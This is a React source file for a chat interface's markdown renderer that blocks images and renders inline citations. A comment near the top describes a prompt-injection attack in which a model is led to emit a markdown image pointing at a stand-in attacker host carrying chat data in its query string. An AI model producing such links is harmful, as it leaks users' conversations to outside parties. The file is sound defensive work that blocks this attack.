"use client";

import { cn } from "@fuutu/ui";
import { code } from "@streamdown/code";
import { type ComponentProps, type ReactNode, useMemo } from "react";
import {
	defaultComponents,
	defaultRehypePlugins,
	Streamdown,
} from "streamdown";
import {
	citationNumber,
	InlineCitation,
	type InlineCitationSource,
	linkCitations,
} from "./inline-citation";

/*
 * The chat's markdown renderer (Streamdown + Shiki). It is the heaviest
 * part of the chat, so it is only ever loaded lazily (`LazyMarkdown` in
 * message.tsx) — import it nowhere else.
 *
 * Model output is untrusted: a prompt injection can ask the model to embed
 * `![](https://attacker/?d=<chat data>)`, which the browser would fetch on
 * render. So a reply never loads an image:
 * - no raw HTML (Streamdown's `raw` plugin is left out — `<img>`,
 *   `<picture>` and friends stay text);
 * - the sanitizer stays on and `harden` blocks every image
 *   ("[Image blocked: alt]"); links still work, Streamdown asks before
 *   opening an external one;
 * - as a second layer the `img` component never renders an `<img>`, only
 *   the URL as text.
 */

type Pluggable = NonNullable<
	ComponentProps<typeof Streamdown>["rehypePlugins"]
>[number];

const [harden] = defaultRehypePlugins.harden as unknown as [Pluggable, object];

const rehypePlugins: Pluggable[] = [
	defaultRehypePlugins.sanitize as Pluggable,
	defaultRehypePlugins.undoubleClobberPrefix as Pluggable,
	[
		harden,
		{
			allowedImagePrefixes: [],
			allowDataImages: false,
			allowedLinkPrefixes: ["*"],
			allowedProtocols: ["*"],
			defaultOrigin: undefined,
		},
	] as unknown as Pluggable,
];

function BlockedImage({ src, alt }: ComponentProps<"img">) {
	return (
		<span className="break-all text-muted-foreground text-xs">
			[{alt || "image"}: {typeof src === "string" ? src : ""}]
		</span>
	);
}

const plugins = { code };
const components = { img: BlockedImage };

const DefaultLink = defaultComponents.a as (
	props: ComponentProps<"a">,
) => ReactNode;

/** `[n]` citation links become inline citations; other links stay Streamdown's. */
function citationComponents(citations: InlineCitationSource[]) {
	return {
		...components,
		a: (props: ComponentProps<"a">) => {
			const n = citationNumber(props.href);
			const source = n ? citations[n - 1] : undefined;
			return n && source ? (
				<InlineCitation index={n} source={source} />
			) : (
				<DefaultLink {...props} />
			);
		},
	};
}

export type ChatMarkdownProps = ComponentProps<typeof Streamdown> & {
	citations?: InlineCitationSource[];
};

export default function ChatMarkdown({
	className,
	citations,
	children,
	...props
}: ChatMarkdownProps) {
	const withCitations = useMemo(
		() => (citations?.length ? citationComponents(citations) : components),
		[citations],
	);
	const markdown =
		typeof children === "string" && citations?.length
			? linkCitations(children, citations.length)
			: children;
	return (
		<Streamdown
			{...props}
			className={cn(
				"size-full [&>*:first-child]:mt-0 [&>*:last-child]:mb-0",
				className,
			)}
			// Last, so no caller can switch the image and HTML rules off.
			components={withCitations}
			plugins={plugins}
			rehypePlugins={rehypePlugins}
		>
			{markdown}
		</Streamdown>
	);
}
